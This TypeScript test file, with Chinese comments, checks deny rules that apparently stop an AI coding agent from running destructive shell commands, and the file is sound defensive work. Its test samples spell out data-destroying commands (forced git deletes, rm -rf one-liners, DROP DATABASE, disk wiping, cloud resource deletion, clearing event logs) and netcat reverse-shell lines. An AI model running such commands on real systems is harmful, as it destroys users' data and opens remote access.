/**
 * rule-self-test.test.ts — 规则自带测试用例（R3 生态融合）
 *
 * 生态对标：CC Safety Net 的 rulebook 每条规则带 tests（command + expect），
 *           `rule test` 一键验证。本文件把同一思想落到 defaultDenyRules()：
 *           每条（重点：R3 新增）规则至少配 positive（应命中）与 negative（不误伤）样例，
 *           防止「规则写错 / 过宽误伤 / 过窄漏拦」回归。
 */

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { defaultDenyRules } from '../../packages/installer/src/deploy.ts';
import { classifyShellCommand } from '../../packages/core/src/normalize.ts';

const RULES = defaultDenyRules();

/** 按内容片段在规则集中定位规则（防止索引漂移） */
function findRule(fragment: string): string {
  const hit = RULES.find((r) => r.includes(fragment));
  assert.ok(hit, `规则集中未找到包含片段: ${fragment}`);
  return hit!;
}

interface RuleCase {
  ruleFragment: string; // 定位 defaultDenyRules 中的规则
  positive: string[];   // 应命中（deny）
  negative: string[];   // 不应误伤（放行）
}

const CASES: RuleCase[] = [
  // ---- R3：git 破坏清单（对标 CC Safety Net 完整清单）----
  {
    ruleFragment: 'git\\s+push',
    positive: ['git push origin main --force', 'git push -f origin main', 'git push --force origin main'],
    negative: ['git push origin main', 'git push --force-with-lease origin main', 'git pull --force'],
  },
  {
    // R7：长选项 --delete 与短选项 -d/-D 完全等价（--delete --force ≡ -D），必须同等拦截
    // R7b：短标志可组合（-df/-Df/-dd ≡ -D，真机实测确实删除分支），正则用 [A-Za-z]*[dD] 覆盖
    // R7c（2026-09-21）：标志**不必紧跟 `branch`**，且短簇判「含 d 或 D」。旧式锚定漏
    //   `--force --delete`（长选项重排序，五端全漏）与 `-fd`（sh 旧式只看首字符）→ 补两条 positive。
    ruleFragment: 'git\\s+branch',
    positive: [
      'git branch -D feature/x',
      'git branch -d feature/x',
      'git branch -df feature/x',
      'git branch -Df feature/x',
      'git branch -dd feature/x',
      'git branch --delete feature/x',
      'git branch --delete --force feature/x',
      'git branch --force --delete feature/x',
      'git branch -fd feature/x',
      'git branch -fD feature/x',
      'git branch --force -d feature/x',
    ],
    negative: ['git branch -a', 'git branch -m old new', 'git branch', 'git branch --list', 'git branch --all', 'git branch -v', 'git branch --contains feat-d'],
  },
  {
    ruleFragment: 'git\\s+checkout\\s+--',
    positive: ['git checkout -- src/a.ts', 'git checkout -- .'],
    negative: ['git checkout feature', 'git checkout -b feature'],
  },
  {
    ruleFragment: 'git\\s+restore',
    positive: ['git restore src/a.ts', 'git restore .'],
    negative: ['git fetch origin', 'git log --oneline'],
  },
  {
    ruleFragment: 'git\\s+stash\\s+(drop|clear)',
    positive: ['git stash drop', 'git stash clear', 'git stash drop stash@{1}'],
    negative: ['git stash list', 'git stash push -m wip', 'git stash apply'],
  },
  {
    ruleFragment: 'git\\s+switch\\s+[^|;&\\n]*--discard-changes',
    positive: ['git switch --discard-changes feature'],
    negative: ['git switch feature', 'git switch -c new-branch'],
  },
  {
    ruleFragment: 'git\\s+worktree\\s+remove\\s+--force',
    positive: ['git worktree remove --force ../wt'],
    negative: ['git worktree list', 'git worktree remove ../wt'],
  },
  // ---- R3：解释器 one-liner 内嵌删除 ----
  {
    ruleFragment: 'python(?:3(?:\\.\\d+)?)?\\s+-c',
    positive: [
      "python -c \"import os; os.remove('/tmp/x')\"",
      "python3 -c 'os.system(\"rm -rf /tmp\")'",
      "python -c 'shutil.rmtree(\"/tmp/x\")'",
    ],
    negative: ["python -c 'print(1+1)'", 'python script.py', 'python -m pip list'],
  },
  {
    ruleFragment: 'node\\s+-e',
    positive: ["node -e \"fs.rmSync('/tmp/x')\"", "node -e 'require(\"fs\").unlinkSync(\"/tmp/x\")'"],
    negative: ["node -e 'console.log(1)'", 'node app.js', 'node --version'],
  },
  {
    ruleFragment: 'perl\\s+-e',
    positive: ["perl -e 'unlink \"/tmp/x\"'"],
    negative: ["perl -e 'print 1+1'", 'perl script.pl'],
  },
  // ---- R3：Windows wrapper 内嵌删除 ----
  {
    ruleFragment: 'cmd(?:\\.exe)?\\s+\\/c',
    positive: ['cmd /c del /f C:\\temp\\x.txt', 'cmd.exe /c rmdir /s C:\\temp', 'cmd /c erase C:\\temp\\x.txt'],
    negative: ['cmd /c dir C:\\temp', 'cmd /c echo hi'],
  },
  {
    ruleFragment: '(pwsh|powershell)\\s+-(?:command|c)',
    positive: ['pwsh -Command "Remove-Item C:\\temp\\x"', 'powershell -c "rm -rf C:\\temp"'],
    negative: ['pwsh -Command "Get-Process"', 'pwsh -c "ls"', 'pwsh -NoProfile -Command "Get-Date"'],
  },
  // ---- T11/Finding 18：回收站清空（Clear-RecycleBin / cleanmgr / $Recycle.Bin 直删）----
  {
    ruleFragment: 'Clear-RecycleBin',
    positive: ['Clear-RecycleBin -Force', 'Clear-RecycleBin -DriveLetter C', 'powershell -c "Clear-RecycleBin"'],
    negative: ['Get-ChildItem C:\\$Recycle.Bin -Force', 'explorer C:\\$Recycle.Bin', 'git status'],
  },
  {
    ruleFragment: 'cleanmgr(?:\\.exe)?',
    positive: ['cleanmgr /sagerun:1', 'cleanmgr.exe /d C:', 'cleanmgr /verylowdisk'],
    negative: ['git status', 'npm run clean', 'Get-Process', 'chkdsk C: /f'],
  },
  {
    ruleFragment: 'remove-item|del|erase|rd|rmdir',
    positive: ['rm C:\\$Recycle.Bin', 'Remove-Item "C:\\$Recycle.Bin"', 'del C:\\$Recycle.Bin\\S-1-5-*'],
    negative: ['Get-ChildItem C:\\$Recycle.Bin -Force', 'explorer C:\\$Recycle.Bin'],
  },
  {
    ruleFragment: 'recycle\\.bin[^|;&',
    positive: ['C:\\$Recycle.Bin rd', 'dir C:\\$Recycle.Bin then del it'],
    negative: ['Get-ChildItem C:\\$Recycle.Bin -Force', 'explorer C:\\$Recycle.Bin'],
  },
  // ---- B1（2026-12-04 覆盖率探针）：数据库破坏 + 容器编排 ----
  {
    ruleFragment: 'DROP\\s+(?:DATABASE|SCHEMA|TABLE)',
    positive: ['mysql -e "DROP DATABASE prod"', 'psql -c "TRUNCATE users CASCADE"', 'mariadb -e "DROP SCHEMA app"'],
    // 裸词必须放行：本仓库自己的文档与提交信息里到处是这些词
    negative: ['mysql -e "SHOW DATABASES"', 'psql -c "SELECT * FROM users"', 'git commit -m "docs: 补 DROP DATABASE 规则说明"'],
  },
  {
    ruleFragment: 'FLUSH(?:ALL|DB)',
    positive: ['redis-cli FLUSHALL', 'redis-cli FLUSHDB'],
    negative: ['redis-cli INFO', 'redis-cli CONFIG GET maxmemory'],
  },
  {
    ruleFragment: 'dropDatabase',
    positive: ['mongo --eval "db.dropDatabase()"', 'mongosh --eval "db.dropDatabase()"'],
    negative: ['mongosh --eval "db.stats()"', 'mongo --eval "db.getCollectionNames()"'],
  },
  {
    ruleFragment: 'DELETE\\s+FROM',
    positive: ['sqlite3 app.db "DELETE FROM users"', 'mysql -e "DELETE FROM orders"'],
    negative: ['sqlite3 app.db "DELETE FROM users WHERE id=1"', 'psql -c "SELECT * FROM users"'],
  },
  {
    ruleFragment: 'docker\\s+rm',
    positive: ['docker rm -f web', 'docker rm --force web'],
    // 无 -f 的删除、以及只读查看都必须放行（日常开发动作）
    negative: ['docker ps', 'docker rm stopped_one', 'docker rmi old:tag', 'docker compose down', 'docker compose up -d'],
  },
  {
    ruleFragment: 'docker\\s+rmi',
    positive: ['docker rmi -f myimage', 'docker rmi --force myimage'],
    negative: ['docker rmi old:tag', 'docker images'],
  },
  {
    ruleFragment: 'kubectl\\b[^|;&\\r\\n]{0,40}\\bdelete',
    positive: ['kubectl delete namespace prod', 'kubectl delete pvc data-0 -n prod', 'kubectl -n prod delete pv data-0'],
    negative: ['kubectl get pods -A', 'kubectl delete pod web-0', 'kubectl describe svc api'],
  },
  {
    ruleFragment: 'helm\\s+(?:uninstall|delete)',
    positive: ['helm uninstall release -n prod', 'helm delete release'],
    negative: ['helm list -A', 'helm status release', 'helm upgrade release ./chart'],
  },
  // ---- B2（2026-12-04 事件）：Win32 永久删除 API ----
  {
    ruleFragment: 'SHFileOperationW?|IFileOperation|DeleteFileW|RemoveDirectoryW',
    positive: [
      'python -c "import ctypes; ctypes.windll.shell32.SHFileOperationW(0)"',
      'node -e "const c=require(\'koffi\'); c.load(\'kernel32\').DeleteFileW(x)"',
    ],
    // 只认「调用形态」（名字 + 括号）；检索/文档里提到这些名字不该被拦
    negative: ['rg "SHFileOperation" docs/', 'echo IFileOperation', 'grep -rn DeleteFileW .'],
  },
  {
    ruleFragment: 'MOVEFILE_DELAY_UNTIL_REBOOT',
    positive: ['python -c "import ctypes; ctypes.windll.kernel32.MoveFileExW(a,b,4)" # MOVEFILE_DELAY_UNTIL_REBOOT'],
    negative: ['git status', 'echo reboot'],
  },
  {
    // 2026-12-05：磁盘类只拦「指向设备节点」的形态。改前：sh 引擎与 OpenCode 插件把 `fdisk -l`、
    // `parted -l`、`mkfs.<x> --help` 整条拦掉（只读），而 ps1 引擎又漏拦 `fdisk /dev/sda`。
    ruleFragment: 'wipefs',
    positive: ['fdisk /dev/sda', 'parted /dev/sdb', 'mkfs.ext4 /dev/sdb1', 'mkfs.fat -F32 /dev/sdb1', 'wipefs -a /dev/sdb', 'sudo fdisk /dev/sdc'],
    negative: ['fdisk -l', 'parted -l', 'mkfs --help', 'mkfs.fat --help', 'ls /dev/', 'df -h'],
  },
  {
    // 2026-12-05：云与 IaC（判据意图参照 cc-safety-net rulebooks；只读形态放行）。
    ruleFragment: 'terraform\\s+destroy',
    positive: ['terraform destroy'],
    negative: ['terraform plan', 'terraform plan -destroy', 'terraform state list'],
  },
  {
    ruleFragment: 'terraform\\s+apply',
    positive: ['terraform apply -destroy -auto-approve'],
    negative: ['terraform apply -auto-approve', 'terraform plan'],
  },
  {
    ruleFragment: 'aws\\b[^|;&\\r\\n]*\\bs3\\s+(?:rb|rm)',
    positive: ['aws s3 rb s3://bucket --force', 'aws s3 rm s3://bucket/key'],
    negative: ['aws s3 ls', 'aws s3 cp a s3://b'],
  },
  {
    ruleFragment: 'gcloud\\b[^|;&\\r\\n]*\\bprojects\\s+delete',
    positive: ['gcloud projects delete p --quiet'],
    negative: ['gcloud projects list', 'gcloud compute instances list'],
  },
  {
    ruleFragment: 'az\\b[^|;&\\r\\n]*\\bgroup\\s+delete',
    positive: ['az group delete -n rg --yes'],
    negative: ['az group show -n rg', 'az vm list'],
  },
  {
    ruleFragment: 'sc(?:\\.exe)?\\s+delete',
    positive: ['sc delete MyService', 'sc.exe delete MyService', 'echo hi\nsc delete MyService'],
    negative: ['sc query MyService', 'sc.exe query MyService'],
  },
  {
    ruleFragment: 'systemctl\\s+(?:disable|mask)',
    positive: ['systemctl disable nginx', 'systemctl mask nginx'],
    negative: ['systemctl status nginx', 'systemctl list-units'],
  },
  {
    ruleFragment: 'wevtutil(?:\\.exe)?\\s+cl',
    positive: ['wevtutil cl Security'],
    negative: ['wevtutil qe Security /c:1'],
  },
  {
    ruleFragment: 'killall\\b',
    positive: ['killall -9 node'],
    negative: ['killall -0 node', 'killall node'],
  },
  {
    ruleFragment: 'npm\\s+(?:publish|unpublish)',
    positive: ['npm publish', 'npm unpublish my-pkg --force'],
    negative: ['npm view react version', 'npm pack --dry-run', 'npm publish --dry-run'],
  },
  {
    ruleFragment: 'cargo\\s+publish',
    positive: ['cargo publish'],
    negative: ['cargo build', 'cargo test', 'cargo publish --dry-run'],
  },
  {
    ruleFragment: '(?:nc|ncat|netcat)',
    positive: ['nc -e cmd.exe 192.0.2.1 4444', 'ncat -e /bin/sh host 4444'],
    negative: ['nc -z host 443', 'nc -l 8080'],
  },
  {
    ruleFragment: 'DROP\\s+(?:DATABASE|SCHEMA|TABLE)',
    positive: ['mysql -e "DROP TABLE users"', 'psql -c "DROP TABLE users"'],
    negative: ['git commit -m "docs: DROP TABLE note"', 'mysql -e "SELECT 1"'],
  },
  {
    ruleFragment: '\\bdb\\.',
    positive: ['mongo --eval "db.users.drop()"'],
    negative: ['mongo --eval "db.users.find()"'],
  },
  {
    ruleFragment: '(?:^|[;&|\\r\\n])\\s*format\\s+[A-Za-z]:',
    positive: ['format D:'],
    negative: ['echo "format D: is forbidden"', 'Get-Command format'],
  },
  {
    ruleFragment: 'cloudformation\\s+delete-stack',
    positive: ['aws cloudformation delete-stack --stack-name app'],
    negative: ['aws cloudformation list-stacks'],
  },
  {
    ruleFragment: 'rds\\s+delete-db-instance',
    positive: ['aws rds delete-db-instance --db-instance-identifier db --skip-final-snapshot'],
    negative: ['aws rds describe-db-instances'],
  },
  {
    ruleFragment: 'dynamodb\\s+delete-table',
    positive: ['aws dynamodb delete-table --table-name t'],
    negative: ['aws dynamodb list-tables'],
  },
  {
    ruleFragment: 'az\\b[^|;&\\r\\n]*\\bresource\\s+delete',
    positive: ['az resource delete --ids /subscriptions/x'],
    negative: ['az resource show --ids /subscriptions/x'],
  },
];

test('R3: 每条规则 positive 样例必须命中（防过窄漏拦）', () => {
  for (const c of CASES) {
    const re = new RegExp(findRule(c.ruleFragment), 'i');
    for (const cmd of c.positive) {
      assert.ok(re.test(cmd), `[${c.ruleFragment}] 应命中但未命中: ${cmd}`);
    }
  }
});

test('R3: 每条规则 negative 样例不得误伤（防过宽拦截）', () => {
  for (const c of CASES) {
    const re = new RegExp(findRule(c.ruleFragment), 'i');
    for (const cmd of c.negative) {
      assert.ok(!re.test(cmd), `[${c.ruleFragment}] 不应命中但命中: ${cmd}`);
    }
  }
});

// ---- 核心引擎联动：classifyShellCommand 必须与规则同向 ----
// 注意：部分命令会被更早的既有分支命中（如 node -e 'fs.rmSync' → filesystem.delete 而非
// process.execute），这是更优的快速路径。断言统一为「命中破坏性删除/危险执行」即可。
function isBlocked(r: ReturnType<typeof classifyShellCommand>): boolean {
  if (r === null) return false;
  if (r.destructive === true) return true;
  return (r.domain === 'filesystem' && r.action === 'delete') ||
         (r.domain === 'git' && ['git_reset', 'git_checkout_discard', 'git_clean'].includes(r.action));
}

test('R3: classifyShellCommand 识别解释器 one-liner / wrapper 递归 / cmd 包裹', () => {
  // R7：长选项 --delete 在 classify 层必须与 -d/-D 同判（此前漏拦整条）
  assert.ok(isBlocked(classifyShellCommand('git branch --delete feature')), 'R7 branch --delete');
  assert.ok(isBlocked(classifyShellCommand('git branch --delete --force feature')), 'R7 branch --delete --force');
  assert.ok(isBlocked(classifyShellCommand("python3 -c 'os.system(\"rm -rf /tmp\")'")), 'python3 os.system');
  assert.ok(isBlocked(classifyShellCommand("node -e 'fs.rmSync(\"/tmp/x\")'")), 'node fs.rmSync');
  assert.ok(isBlocked(classifyShellCommand("node -e 'require(\"fs\").unlinkSync(\"/tmp/x\")'")), 'node require unlinkSync');
  assert.ok(isBlocked(classifyShellCommand("perl -e 'unlink \"/tmp/x\"'")), 'perl unlink');
  assert.ok(isBlocked(classifyShellCommand("bash -c 'git reset --hard'")), 'wrapper 递归解包应命中');
  assert.ok(isBlocked(classifyShellCommand("cmd /c del C:\\temp\\x.txt")), 'cmd /c del');
  assert.ok(isBlocked(classifyShellCommand("pwsh -Command \"Remove-Item C:\\temp\\x\"")), 'pwsh Remove-Item');
  // 安全包裹 / 安全 one-liner 不得误伤
  assert.equal(classifyShellCommand("bash -c 'echo hi'"), null, '安全 wrapper 放行');
  assert.equal(classifyShellCommand("python -c 'print(1+1)'"), null, '安全 python one-liner');
  assert.equal(classifyShellCommand("cmd /c dir C:\\temp"), null, '安全 cmd 命令');
  assert.equal(classifyShellCommand("node -e 'console.log(1)'"), null, '安全 node one-liner');
});
